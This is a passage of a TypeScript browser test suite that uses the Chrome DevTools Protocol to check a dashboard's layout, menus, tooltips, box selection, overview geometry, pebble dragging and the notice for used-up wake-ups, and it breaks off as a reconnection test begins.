                  if (ox > 1 && oy > 1) overlaps.push(ids[i][0] + "<->" + ids[j][0]);
                }
              }
            }
            return {
              scrollW: document.documentElement.scrollWidth,
              innerW: window.innerWidth,
              overlaps,
            };
          })()`,
        );
        assert.ok(
          layout.scrollW <= layout.innerW + 1,
          `Ops must not overflow at ${vp.width}px: ${JSON.stringify(layout)}`,
        );
        assert.deepEqual(
          layout.overlaps,
          [],
          `Top bar elements must not overlap at ${vp.width}px: ${layout.overlaps.join(", ")}`,
        );
      }
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1360,
        height: 860,
        deviceScaleFactor: 2,
        mobile: false,
      });

      // Back to Board -> verify Permission Lens + Orbital Cosmos
      await cdp.click('button[data-view="now"]');
      await cdp.waitFor('!document.getElementById("view-now").hidden');

      // Top-left line picker menu must stay open after async line.list returns, switch lines, and toggle closed
      await cdp.click("#line-picker-btn");
      await cdp.waitFor(
        '!document.getElementById("ui-menu").hidden && Number.parseFloat(getComputedStyle(document.getElementById("ui-menu")).opacity) >= 0.99',
      );
      await new Promise((r) => setTimeout(r, 200));
      const menuState = await cdp.eval<{
        hidden: boolean;
        display: string;
        opacity: number;
        isVisible: boolean;
        triggerOpen: boolean;
        expanded: string | null;
        options: string[];
      }>(`(() => {
        const m = document.getElementById("ui-menu");
        const btn = document.getElementById("line-picker-btn");
        return {
          hidden: m.hidden,
          display: getComputedStyle(m).display,
          opacity: Number.parseFloat(getComputedStyle(m).opacity),
          isVisible: m.classList.contains("is-visible"),
          triggerOpen: btn.classList.contains("is-open"),
          expanded: btn.getAttribute("aria-expanded"),
          options: Array.from(m.querySelectorAll('[role="option"] .ui-menu-lbl')).map((n) => n.textContent ?? ""),
        };
      })()`);
      assert.equal(menuState.hidden, false, "line menu must stay open after async line.list");
      assert.notEqual(menuState.display, "none", "line menu must remain visible");
      assert.equal(menuState.isVisible, true, "line menu must have .is-visible when open");
      assert.ok(
        menuState.opacity >= 0.99,
        `line menu must be opaque when open: ${JSON.stringify(menuState)}`,
      );
      assert.equal(menuState.triggerOpen, true, "line picker trigger must have .is-open when open");
      assert.equal(menuState.expanded, "true");
      assert.ok(menuState.options.includes("my-fleet"), JSON.stringify(menuState));
      assert.ok(menuState.options.includes("starter"), JSON.stringify(menuState));

      // Second click on trigger toggles menu closed
      await cdp.click("#line-picker-btn");
      await cdp.waitFor(
        'document.getElementById("ui-menu").hidden && !document.getElementById("ui-menu").classList.contains("is-visible") && !document.getElementById("line-picker-btn").classList.contains("is-open")',
      );

      // Re-open, focus `starter` immediately (before async line.list returns), and assert exact node keeps focus
      const focusPreserved = await cdp.eval<boolean>(`(async () => {
        document.getElementById("line-picker-btn").click();
        const m = document.getElementById("ui-menu");
        if (!m || m.hidden) return false;
        const opt = Array.from(m.querySelectorAll('[role="option"]'))
          .find((el) => el.dataset.value === "starter");
        if (!opt) return false;
        opt.focus();
        if (document.activeElement !== opt) return false;
        await new Promise((r) => setTimeout(r, 250));
        return !m.hidden && document.activeElement === opt && opt.dataset.value === "starter";
      })()`);
      assert.equal(
        focusPreserved,
        true,
        "focused line menu option must keep exact DOM node and focus across async line.list refresh",
      );
      const switched = await cdp.eval<boolean>(`(() => {
        const opt = Array.from(document.querySelectorAll('#ui-menu [role="option"]'))
          .find((el) => el.querySelector(".ui-menu-lbl")?.textContent === "starter");
        if (!opt) return false;
        opt.click();
        return true;
      })()`);
      assert.equal(switched, true, "starter option must be clickable inside open line menu");
      await cdp.waitFor(
        'document.getElementById("ui-menu").hidden && document.getElementById("line-select").value === "starter"',
      );
      // Switch back to my-fleet for remaining Board checks (#732 in-place seats + Sources heading & tooltips)
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        'document.querySelectorAll("#territory-graph [data-seat]").length >= 5 && document.querySelectorAll("#tl-body .tl-row").length > 0',
      );

      const board732 = await cdp.eval<{
        hasSwimlaneEl: boolean;
        inPlaceNeedsNodes: number;
        sourcesHeading: string | null;
        headingAboveSources: boolean;
      }>(`(() => {
        const head = document.querySelector('#territory-graph [data-sources-heading="1"]');
        const hr = head?.getBoundingClientRect();
        const srcTops = Array.from(document.querySelectorAll("#territory-graph .t-src")).map(
          (s) => s.getBoundingClientRect().top,
        );
        return {
          hasSwimlaneEl: document.getElementById("attention-swimlane") !== null,
          inPlaceNeedsNodes: ["ui", "api", "ios"].filter(
            (s) => document.querySelector(\`#territory-graph .t-node[data-seat="\${s}"]\`) !== null,
          ).length,
          sourcesHeading: head?.textContent ?? null,
          headingAboveSources: Boolean(hr && srcTops.length > 0 && hr.bottom <= Math.min(...srcTops) + 2),
        };
      })()`);
      assert.equal(board732.hasSwimlaneEl, false, "retired #attention-swimlane slot removed");
      assert.equal(board732.inPlaceNeedsNodes, 3, "Needs-you seats stay in place on the board");
      assert.equal(
        board732.sourcesHeading,
        "Sources",
        "board must show 'Sources' heading over sources",
      );
      assert.equal(
        board732.headingAboveSources,
        true,
        "'Sources' heading must sit above source wedges",
      );

      await cdp.waitFor(
        `(() => {
          const f = document.querySelector('#territory-graph .t-src[data-source="feishu"]');
          if (!f) return false;
          const r = f.getBoundingClientRect();
          if (r.width <= 0 || r.height <= 0) return false;
          const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
          return hit !== null && (hit === f || f.contains(hit));
        })()`,
      );
      // Pointing at feishu (connected) and cron (not connected) explains what a source is and its connection state.
      const { text: feishuTip } = await cdp.hoverForCanvasTooltip(
        '#territory-graph .t-src[data-source="feishu"]',
        { expectedText: "feishu" },
      );
      assert.ok(
        feishuTip.includes("feishu · connected") &&
          feishuTip.includes(
            "A source: a script, a timer or a connector that sends messages here. Nothing can be sent to it.",
          ) &&
          !feishuTip.includes("Connected."),
        `unexpected feishu source tooltip: ${feishuTip}`,
      );
      const { text: cronTip } = await cdp.hoverForCanvasTooltip(
        '#territory-graph .t-src[data-source="cron"]',
        { expectedText: "cron" },
      );
      assert.ok(
        cronTip.includes("cron · not connected") &&
          cronTip.includes(
            "A source: a script, a timer or a connector that sends messages here. Nothing can be sent to it.",
          ) &&
          !cronTip.includes("Not connected."),
        `unexpected cron source tooltip: ${cronTip}`,
      );

      await cdp.click("#lens-perm-btn");
      await cdp.waitFor(
        'document.getElementById("lens-perm-btn").classList.contains("is-on") && document.documentElement.dataset.canvasLens === "perm" && document.querySelector("#territory-graph .t-perm-badge") !== null',
      );
      await cdp.click("#territory-graph .t-perm-badge");
      await cdp.waitFor(
        '!document.getElementById("now-receipt").hidden && (document.getElementById("now-receipt").textContent ?? "").includes("batolin rules check")',
      );
      await cdp.click("#lens-perm-btn");
      await cdp.waitFor(
        '!document.getElementById("lens-perm-btn").classList.contains("is-on") && document.documentElement.dataset.canvasLens === "flow"',
      );

      // Verify Box Select mode (.is-select-mode), full-containment marquee selection, count badge, Esc clear, and dock non-overlap
      await cdp.click("#tool-select-btn");
      const marqueeCheck = await cdp.eval<{
        selectModeClass: boolean;
        dockClearOfRail: boolean;
        dockClearOfSkydive: boolean;
        selectedCountText: string;
        hasGroupBox: boolean;
        clearedAfterEsc: boolean;
      }>(`(() => {
        const vp = document.getElementById("territory-viewport");
        const selectModeClass = vp.classList.contains("is-select-mode");
        const dockR = document.getElementById("canvas-left-dock").getBoundingClientRect();
        const railEl = document.getElementById("account-rail");
        const railR = railEl.getBoundingClientRect();
        const skyR = document.getElementById("skydive-pill").getBoundingClientRect();
        const overlaps = (a, b) =>
          a.width > 0 && a.height > 0 && b.width > 0 && b.height > 0 &&
          a.left < b.right && a.right > b.left && a.top < b.bottom && a.bottom > b.top;
        const dockClearOfRail = railEl.hidden || !overlaps(dockR, railR);
        const dockClearOfSkydive = !overlaps(dockR, skyR);

        const boxes = Array.from(document.querySelectorAll("#territory-graph .t-node:not(.is-hub)"))
          .map((g) => ({
            seat: g.getAttribute("data-seat"),
            rect: (g.querySelector(".t-node-box") || g).getBoundingClientRect(),
          }))
          .filter((x) => x.seat && x.rect.width > 20 && x.rect.height > 20)
          .sort((a, b) => a.rect.left - b.rect.left || a.rect.top - b.rect.top);
        const target = boxes[0];
        const neighbor = boxes.find((b) => b.seat !== target.seat && b.rect.left > target.rect.right - 4);
        const x1 = Math.floor(target.rect.left - 3);
        const y1 = Math.floor(target.rect.top - 3);
        const x2 = Math.ceil(neighbor ? Math.min(neighbor.rect.left + 14, neighbor.rect.right - 20) : target.rect.right + 3);
        const y2 = Math.ceil(target.rect.bottom + 3);
        vp.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, pointerId: 41, button: 0, clientX: x1, clientY: y1 }));
        vp.dispatchEvent(new PointerEvent("pointermove", { bubbles: true, pointerId: 41, button: 0, clientX: x2, clientY: y2 }));
        vp.dispatchEvent(new PointerEvent("pointerup", { bubbles: true, pointerId: 41, button: 0, clientX: x2, clientY: y2 }));
        return new Promise((resolve) => requestAnimationFrame(() => {
          const badge = document.getElementById("sel-count-badge");
          const selectedCountText = badge.hidden ? "" : badge.textContent;
          const hasGroupBox = document.querySelector("#territory-graph .t-sel-group-box") !== null;
          window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
          requestAnimationFrame(() => {
            const clearedAfterEsc =
              badge.hidden && document.querySelector("#territory-graph .t-sel-group-box") === null;
            resolve({
              selectModeClass,
              dockClearOfRail,
              dockClearOfSkydive,
              selectedCountText,
              hasGroupBox,
              clearedAfterEsc,
            });
          });
        }));
      })()`);
      assert.equal(
        marqueeCheck.selectModeClass,
        true,
        "Box Select tool must apply .is-select-mode",
      );
      assert.equal(
        marqueeCheck.dockClearOfRail,
        true,
        "canvas-left-dock must not overlap account-rail",
      );
      assert.equal(
        marqueeCheck.dockClearOfSkydive,
        true,
        "canvas-left-dock must not overlap skydive-pill",
      );
      assert.match(marqueeCheck.selectedCountText, /^\d+ selected ×$/);
      assert.equal(
        marqueeCheck.hasGroupBox,
        true,
        "marquee selection must render .t-sel-group-box",
      );
      assert.equal(marqueeCheck.clearedAfterEsc, true, "Escape must clear board multi-selection");
      await cdp.click("#tool-pan-btn");

      await cdp.click("#overview-toggle-btn");
      await cdp.waitFor('!document.getElementById("constellation-view").hidden');
      const cosmosCheck = await cdp.eval<{
        territoryHidden: boolean;
        territoryDisplay: string;
        hudDisplay: string;
        toolsDisplay: string;
        minimapDisplay: string;
      }>(`({
        territoryHidden: document.getElementById("territory-viewport").hidden,
        territoryDisplay: getComputedStyle(document.getElementById("territory-viewport")).display,
        hudDisplay: getComputedStyle(document.getElementById("zoom-hud")).display,
        toolsDisplay: getComputedStyle(document.getElementById("canvas-left-dock")).display,
        minimapDisplay: getComputedStyle(document.getElementById("canvas-minimap")).display,
      })`);
      assert.equal(
        cosmosCheck.territoryHidden,
        true,
        "single-line board must be hidden in Overview",
      );
      assert.equal(cosmosCheck.territoryDisplay, "none");
      assert.equal(cosmosCheck.hudDisplay, "none");
      assert.equal(cosmosCheck.toolsDisplay, "none");
      assert.equal(cosmosCheck.minimapDisplay, "none");
      await assertNoVisibleHidden("overview");
      await cdp.waitFor('document.querySelectorAll("#cosmos-stage [data-const-line]").length >= 3');

      // Resize to 1470x860 (real desktop width) and verify full Power-Voronoi geometry, zero flat cuts,
      // zero label/badge/dot overlaps, rest-visible near/at tethers, obstacle-free hover card, and pinned drag!
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1470,
        height: 860,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await new Promise((r) => setTimeout(r, 180));
      await cdp.waitFor('document.querySelectorAll("#cosmos-stage [data-const-line]").length >= 3');

      const pebbleCheck = await cdp.eval<{
        islandCount: number;
        surfaceCount: number;
        hasGrainPattern: boolean;
        fillStrokeWidth: string;
        vpW: number;
        vpH: number;
        svgW: number;
        svgH: number;
        nearOrAtRestVisible: number;
        okRestHidden: number;
        geometryIssues: string[];
      }>(`(() => {
        const vp = document.getElementById("cosmos-viewport").getBoundingClientRect();
        const svg = document.querySelector("#cosmos-stage svg");
        const sr = svg.getBoundingClientRect();
        const fill = svg.querySelector(".c-pebble-fill");
        const overlaps = (a, b, pad = 0) =>
          a.width > 0 && a.height > 0 && b.width > 0 && b.height > 0 &&
          a.left < b.right - pad && a.right > b.left + pad &&
          a.top < b.bottom - pad && a.bottom > b.top + pad;

        const geometryIssues = [];
        for (const isl of svg.querySelectorAll("[data-const-line]")) {
          const line = isl.getAttribute("data-const-line");
          const hit = isl.querySelector(".c-pebble-hit");
          const pr = hit.getBoundingClientRect();
          const nameEl = isl.querySelector(".c-isl-name");
          const metaEl = isl.querySelector(".c-isl-meta");
          const badgeEl = isl.querySelector(".c-isl-badge rect");
          const celestialEl = isl.querySelector(".c-isl-celestial");
          const jumpEl = isl.querySelector(".cc-quick-btn rect");

          // Verify seat-arc interior: 4-point center emblem, zero solid circle seat dots, legible !/× shapes, and busy-count parity
          if (!celestialEl) {
            geometryIssues.push(line + ": missing .c-isl-celestial interior");
          } else {
            if (celestialEl.querySelectorAll(".c-star-glyph").length < 1) {
              geometryIssues.push(line + ": missing .c-star-glyph inside celestial interior");
            }
            // Verify non-color geometric shape cues appear for failed (cross) and blocked (exclamation) seats
            if (line === "scale-fleet") {
              const shapes = new Set(Array.from(celestialEl.querySelectorAll("[data-seat-shape]")).map((el) => el.getAttribute("data-seat-shape")));
              for (const need of ["cross", "exclamation", "solid-arc", "open-arc"]) {
                if (!shapes.has(need)) {
                  geometryIssues.push(line + ": missing non-color shape " + need + " (got " + [...shapes].join(",") + ")");
                }
              }
            }
            for (const ex of celestialEl.querySelectorAll('[data-seat-shape="exclamation"]')) {
              const er = ex.getBoundingClientRect();
              if (er.height < 9 || er.width < 3) {
                geometryIssues.push(line + ": exclamation glyph too small (" + er.width.toFixed(1) + "x" + er.height.toFixed(1) + "px)");
              }
            }
            for (const c of celestialEl.querySelectorAll("circle")) {
              if (!c.classList.contains("c-nebula-veil")) {
                geometryIssues.push(line + ": unexpected solid circle inside celestial interior");
              }
            }
            // Verify working solid-arc count matches "N busy" count on every island (including team-line)
            const workingArcCount = celestialEl.querySelectorAll('[data-seat-shape="solid-arc"]').length;
            const metaText = metaEl?.textContent ?? "";
            const busyMatch = /(\\d+)\\s+busy/.exec(metaText);
            const busyTextCount = busyMatch ? Number(busyMatch[1]) : 0;
            if (workingArcCount !== busyTextCount) {
              geometryIssues.push(line + ": working arcs (" + workingArcCount + ") !== meta busy (" + busyTextCount + " in '" + metaText + "')");
            }
          }

          // Verify no premature truncation on starter and my-fleet
          if (line === "starter" && (nameEl?.textContent ?? "") !== "starter") {
            geometryIssues.push("starter: name truncated to '" + (nameEl?.textContent ?? "") + "'");
          }
          if (line === "my-fleet") {
            const mt = metaEl?.textContent ?? "";
            if (!mt.includes("3 busy") || mt.includes("…")) {
              geometryIssues.push("my-fleet: meta truncated to '" + mt + "'");
            }
          }

          // 1. No flat bottom/top cut against the pebble's bounding radius or resource spine
          for (const res of svg.querySelectorAll(".c-res")) {
            const rr = res.getBoundingClientRect();
            if (overlaps(pr, rr, 1)) {
              geometryIssues.push(line + ": pebble overlaps resource card");
            }
          }
          // Verify hit path stays round at the bottom (last vertices don't form a long flat horizontal chord)
          const dStr = hit.getAttribute("d") || "";
          const pts = [];
          const re = /[ML]\\s*([0-9.-]+)\\s+([0-9.-]+)/g;
          let m;
          while ((m = re.exec(dStr)) !== null) pts.push({ x: Number(m[1]), y: Number(m[2]) });
          if (pts.length >= 6) {
            const maxY = Math.max(...pts.map((p) => p.y));
            const flatBottomPts = pts.filter((p) => Math.abs(p.y - maxY) < 0.8);
            if (flatBottomPts.length >= 2) {
              const span = Math.max(...flatBottomPts.map((p) => p.x)) - Math.min(...flatBottomPts.map((p) => p.x));
              if (span > 55) geometryIssues.push(line + ": flat bottom cut span=" + span.toFixed(1));
            }
          }

          // 2. Line name and meta stay strictly inside the pebble's horizontal & vertical bounds
          if (nameEl) {
            const nr = nameEl.getBoundingClientRect();
            if (nr.left < pr.left + 2 || nr.right > pr.right - 2) {
              geometryIssues.push(line + ": name overflows pebble (" + nr.left.toFixed(1) + ".." + nr.right.toFixed(1) + " vs " + pr.left.toFixed(1) + ".." + pr.right.toFixed(1) + ")");
            }
            if (celestialEl && overlaps(celestialEl.getBoundingClientRect(), nr, 0.5)) {
              geometryIssues.push(line + ": celestial interior overlaps line name");
            }
          }
          if (metaEl) {
            const mr = metaEl.getBoundingClientRect();
            if (mr.left < pr.left + 1 || mr.right > pr.right - 1) {
              geometryIssues.push(line + ": meta overflows pebble");
            }
          }
          // 3. Badge must never overlap celestial interior, line name, or jump button
          if (badgeEl) {
            const br = badgeEl.getBoundingClientRect();
            if (celestialEl && overlaps(celestialEl.getBoundingClientRect(), br, 0.5)) {
              geometryIssues.push(line + ": badge covers celestial interior");
            }
            if (nameEl && overlaps(nameEl.getBoundingClientRect(), br, 0.5)) {
              geometryIssues.push(line + ": badge covers line name");
            }
            if (jumpEl && overlaps(jumpEl.getBoundingClientRect(), br, 0.5)) {
              geometryIssues.push(line + ": badge covers Jump button");
            }
          }
        }

        // Verify every resource card's name & subtitle keep >= 6px margin from the right card border,
        // and initial wing placement puts shared devices on the left and shared account quotas on the right.
        const islandCenterMeanX =
          Array.from(svg.querySelectorAll("[data-const-line]"))
            .map((isl) => {
              const pr = isl.querySelector(".c-pebble-hit")?.getBoundingClientRect();
              return pr ? pr.left + pr.width / 2 : sr.left + sr.width / 2;
            })
            .reduce((a, b) => a + b, 0) /
          Math.max(1, svg.querySelectorAll("[data-const-line]").length);
        for (const res of svg.querySelectorAll(".c-res")) {
          const box = res.querySelector(".c-res-box")?.getBoundingClientRect();
          if (!box) continue;
          const rid = res.getAttribute("data-cosmos-res") ?? "";
          const rcx = box.left + box.width / 2;
          if (rid.startsWith("dev:") && rcx >= islandCenterMeanX) {
            geometryIssues.push(rid + " expected on left wing, got centerX=" + rcx.toFixed(1));
          }
          if (rid.startsWith("quota:") && rcx <= islandCenterMeanX) {
            geometryIssues.push(rid + " expected on right wing, got centerX=" + rcx.toFixed(1));
          }
          for (const cls of [".c-res-name", ".c-res-sub"]) {
            const te = res.querySelector(cls);
            if (!te) continue;
            const tr = te.getBoundingClientRect();
            if (tr.right > box.right - 6) {
              geometryIssues.push(rid + " " + cls + " ('" + (te.textContent ?? "") + "') too close to right border (gap=" + (box.right - tr.right).toFixed(1) + "px)");
            }
          }
        }

        let nearOrAtRestVisible = 0;
        let okRestHidden = 0;
        for (const t of svg.querySelectorAll(".c-tether")) {
          const op = Number.parseFloat(getComputedStyle(t).opacity || "0");
          if (t.classList.contains("is-quota") && (t.classList.contains("is-hot") || t.classList.contains("is-crit"))) {
            if (op >= 0.5) nearOrAtRestVisible += 1;
          } else if (op <= 0.05) {
            okRestHidden += 1;
          }
        }
        return {
          islandCount: svg.querySelectorAll("[data-const-line]").length,
          surfaceCount: svg.querySelectorAll(".c-pebble-surface[clip-path]").length,
          hasGrainPattern: svg.querySelector("pattern#c-grain-tile") !== null,
          fillStrokeWidth: fill ? getComputedStyle(fill).strokeWidth : "",
          vpW: Math.round(vp.width),
          vpH: Math.round(vp.height),
          svgW: Math.round(sr.width),
          svgH: Math.round(sr.height),
          nearOrAtRestVisible,
          okRestHidden,
          geometryIssues,
        };
      })()`);
      assert.ok(pebbleCheck.islandCount >= 3, "overview must render multi-line pebble islands");
      assert.equal(pebbleCheck.surfaceCount, pebbleCheck.islandCount);
      assert.equal(pebbleCheck.hasGrainPattern, true, "cached SVG film-grain tile must be present");
      assert.equal(
        pebbleCheck.fillStrokeWidth,
        "0px",
        "pebbles must remain borderless (0px stroke)",
      );
      assert.ok(
        pebbleCheck.svgW >= pebbleCheck.vpW - 8 && pebbleCheck.svgH >= pebbleCheck.vpH - 8,
        `pebble cosmos SVG must fill viewport: ${JSON.stringify(pebbleCheck)}`,
      );
      assert.deepEqual(
        pebbleCheck.geometryIssues,
        [],
        `1470px pebble drawing must have zero flat cuts, label overflows, or badge/dot collisions: ${pebbleCheck.geometryIssues.join("; ")}`,
      );
      assert.ok(
        pebbleCheck.nearOrAtRestVisible >= 1,
        "near/at shared quota tethers must remain visible at rest",
      );
      assert.ok(pebbleCheck.okRestHidden >= 1, "normal ok tethers stay hidden at rest");
      await cdp.screenshot("04-overview-1470");

      // PR #568 anti-regression + hover card obstacle avoidance (must never cover resource cards or highlighted tethers)
      const hoverTargets = await cdp.eval<{
        ix: number;
        iy: number;
        bx: number;
        by: number;
        resPts: { id: string; x: number; y: number }[];
      }>(`(() => {
        const isl = document.querySelector("#cosmos-stage [data-const-line]");
        const ir = isl.getBoundingClientRect();
        const vr = document.getElementById("cosmos-viewport").getBoundingClientRect();
        const resPts = Array.from(document.querySelectorAll("#cosmos-stage .c-res")).map((r) => {
          const b = r.getBoundingClientRect();
          return { id: r.getAttribute("data-cosmos-res") ?? "", x: b.left + b.width / 2, y: b.top + b.height / 2 };
        });
        return {
          ix: ir.left + ir.width / 2,
          iy: ir.top + ir.height / 2,
          bx: vr.left + 12,
          by: vr.top + 12,
          resPts,
        };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseMoved",
        x: hoverTargets.ix,
        y: hoverTargets.iy,
      });
      await cdp.waitFor('document.querySelectorAll("#cosmos-stage .c-island.is-dim").length >= 1');

      // Hover each resource card and verify tooltip covers zero neighboring resource cards and zero highlighted tethers
      for (const rp of hoverTargets.resPts) {
        await cdp.send("Input.dispatchMouseEvent", {
          type: "mouseMoved",
          x: rp.x,
          y: rp.y,
        });
        await cdp.waitFor('!document.getElementById("cosmos-tooltip").hidden');
        const tipCollisions = await cdp.eval<string[]>(`(() => {
          const tip = document.getElementById("cosmos-tooltip").getBoundingClientRect();
          const svg = document.querySelector("#cosmos-stage svg");
          const ctm = svg.getScreenCTM();
          const issues = [];
          const overlaps = (a, b) =>
            a.left < b.right && a.right > b.left && a.top < b.bottom && a.bottom > b.top;
          for (const card of svg.querySelectorAll(".c-res")) {
            if (overlaps(tip, card.getBoundingClientRect())) {
              issues.push("covers card " + card.getAttribute("data-cosmos-res"));
            }
          }
          for (const t of svg.querySelectorAll(".c-tether.is-hi")) {
            const len = t.getTotalLength();
            for (let k = 0; k <= 16; k++) {
              const p = t.getPointAtLength((len * k) / 16);
              const sx = p.x * ctm.a + ctm.e;
              const sy = p.y * ctm.d + ctm.f;
              if (sx >= tip.left && sx <= tip.right && sy >= tip.top && sy <= tip.bottom) {
                issues.push("covers highlighted tether");
                break;
              }
            }
          }
          return issues;
        })()`);
        assert.deepEqual(
          tipCollisions,
          [],
          `hovering resource ${rp.id} must not cover cards or dashed tethers: ${tipCollisions.join(", ")}`,
        );
      }

      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseMoved",
        x: hoverTargets.bx,
        y: hoverTargets.by,
      });
      await cdp.waitFor('document.querySelectorAll("#cosmos-stage .c-island.is-dim").length === 0');
      const dimAfterLeave = await cdp.eval<number>(
        'document.querySelectorAll("#cosmos-stage .is-dim").length',
      );
      assert.equal(dimAfterLeave, 0, "leaving a pebble island must clear every dimmed node (#568)");

      // Real pointer drag 270px to the left: must HOLD its exact drop point (neither pushed back nor pushed on) and persist
      const dragBefore = await cdp.eval<{
        line: string;
        x: number;
        y: number;
        nx: number;
        ny: number;
      }>(`(() => {
        const isl = document.querySelector("#cosmos-stage [data-const-line]");
        const line = isl.getAttribute("data-const-line") ?? "";
        const b = isl.querySelector(".c-pebble-hit").getBoundingClientRect();
        const surf = document.querySelector('#cosmos-stage [data-pebble-surface="' + line + '"] > g');
        const m = (surf?.getAttribute("transform") || "").match(/translate\\(([-\\d.]+) ([-\\d.]+)\\)/);
        return {
          line,
          x: b.left + b.width / 2,
          y: b.top + b.height / 2,
          nx: m ? Number(m[1]) : 0,
          ny: m ? Number(m[2]) : 0,
        };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseMoved",
        x: dragBefore.x,
        y: dragBefore.y,
      });
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mousePressed",
        x: dragBefore.x,
        y: dragBefore.y,
        button: "left",
        clickCount: 1,
      });
      for (let s = 1; s <= 6; s++) {
        await cdp.send("Input.dispatchMouseEvent", {
          type: "mouseMoved",
          x: dragBefore.x - s * 45,
          y: dragBefore.y - s * 4,
          // Both, as a real mouse's: without the button Chrome takes it for let go of, and the pebble
          // loses the pointer as soon as a frame falls between two moves.
          button: "left",
          buttons: 1,
        });
      }
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseReleased",
        x: dragBefore.x - 270,
        y: dragBefore.y - 24,
        button: "left",
        clickCount: 1,
      });
      const atDrop = await cdp.eval<{ nx: number; ny: number }>(`(() => {
        const surf = document.querySelector('#cosmos-stage [data-pebble-surface="' + ${JSON.stringify(dragBefore.line)} + '"] > g');
        const m = (surf?.getAttribute("transform") || "").match(/translate\\(([-\\d.]+) ([-\\d.]+)\\)/);
        return { nx: m ? Number(m[1]) : 0, ny: m ? Number(m[2]) : 0 };
      })()`);
      // Wait 750ms to verify neighbours make way without pushing the dropped pebble off its spot (#658)
      await new Promise((r) => setTimeout(r, 750));
      const afterDrag = await cdp.eval<{
        nx: number;
        ny: number;
        persisted: boolean;
        saved: { x: number; y: number } | null;
      }>(`(() => {
        const line = ${JSON.stringify(dragBefore.line)};
        const surf = document.querySelector('#cosmos-stage [data-pebble-surface="' + line + '"] > g');
        const m = (surf?.getAttribute("transform") || "").match(/translate\\(([-\\d.]+) ([-\\d.]+)\\)/);
        const raw = sessionStorage.getItem("batolin.ui.cosmos.pos.v1");
        const parsed = raw ? JSON.parse(raw) : null;
        return {
          nx: m ? Number(m[1]) : 0,
          ny: m ? Number(m[2]) : 0,
          persisted: Boolean(raw),
          saved: parsed?.[line] ?? null,
        };
      })()`);
      const movedLeftPx = dragBefore.nx - afterDrag.nx;
      const driftX = Math.abs(afterDrag.nx - atDrop.nx);
      const driftY = Math.abs(afterDrag.ny - atDrop.ny);
      assert.ok(
        driftX <= 1 && driftY <= 1,
        `dragged pebble island (${dragBefore.line}) must hold its exact drop point instead of being pushed by neighbours (driftX=${driftX.toFixed(1)}px, driftY=${driftY.toFixed(1)}px)`,
      );
      assert.ok(
        movedLeftPx >= 255 && movedLeftPx <= 285,
        `dragged pebble island (${dragBefore.line}) must rest near the 270px drop displacement (movedLeft=${movedLeftPx.toFixed(1)}px)`,
      );
      assert.equal(afterDrag.persisted, true, "dragged pebble positions persist in sessionStorage");
      assert.ok(
        afterDrag.saved !== null &&
          Math.abs(afterDrag.saved.x - afterDrag.nx) <= 2 &&
          Math.abs(afterDrag.saved.y - afterDrag.ny) <= 2,
        `persisted coordinate must match resting pebble center (${JSON.stringify(afterDrag.saved)} vs ${afterDrag.nx},${afterDrag.ny})`,
      );
      await cdp.send("Emulation.clearDeviceMetricsOverride");

      await cdp.click("#const-exit-btn");
      await cdp.waitFor('document.getElementById("constellation-view").hidden');
      const backDisplay = await cdp.eval<string>(
        'getComputedStyle(document.getElementById("territory-viewport")).display',
      );
      assert.notEqual(
        backDisplay,
        "none",
        "single-line board must be restored on exiting Overview",
      );

      assert.deepEqual(cdp.pageErrors, [], `Uncaught page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(
        cdp.consoleErrors,
        [],
        `Console/CSP errors: ${cdp.consoleErrors.join("; ")}`,
      );
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if app.js does not tell the note that another line is shown: it would come, or stay with
  // the line before's words, up to a minute late (#702); or if the page's head lies over it.
  it("a line whose wake-ups are used up says so at its top, another one does not", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("line-select")?.options.length > 0',
      );
      const show = (line: string) =>
        cdp.eval(`(() => {
          const sel = document.getElementById("line-select");
          sel.value = ${JSON.stringify(line)};
          sel.dispatchEvent(new Event("change", { bubbles: true }));
        })()`);
      const note = 'document.getElementById("wakes-note")';
      await show("my-fleet");
      await cdp.waitFor("document.querySelector('#territory-graph [data-seat=\"ui\"]') !== null");
      assert.equal(await cdp.eval<boolean>(`${note}.hidden`), true);
      await show("solo-desk");
      await cdp.waitFor(`!${note}.hidden`);
      assert.match(
        await cdp.eval<string>(`${note}.textContent`),
        /^No wake-ups left on this line for this computer: all 1000 .* Limit: line_day in/,
      );
      const onTop = await cdp.eval<boolean>(`(() => {
        const r = ${note}.getBoundingClientRect();
        const at = (x, y) => document.elementFromPoint(x, y)?.closest("#wakes-note") !== null;
        return [r.left + 8, (r.left + r.right) / 2, r.right - 8].every(
          (x) => at(x, r.top + 3) && at(x, r.bottom - 3),
        );
      })()`);
      assert.equal(onTop, true, "nothing lies over it");
      await show("my-fleet");
      await cdp.waitFor(`${note}.hidden`);
      assert.deepEqual(cdp.pageErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if app.js does not tell the drawer that its connection is gone, or is there again: the
  // conversation would stop without a word, or stay "not live" for good (#701).
  it("a conversation goes on after the page's connection was lost, nothing in it twice", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const Real = window.WebSocket;
          window.__sockets = [];
          window.WebSocket = class extends Real {
            constructor(...args) {
              super(...args);
              window.__sockets.push(this);
            }
          };
        })();`,
      });
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("line-select")?.options.length > 0',
      );
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
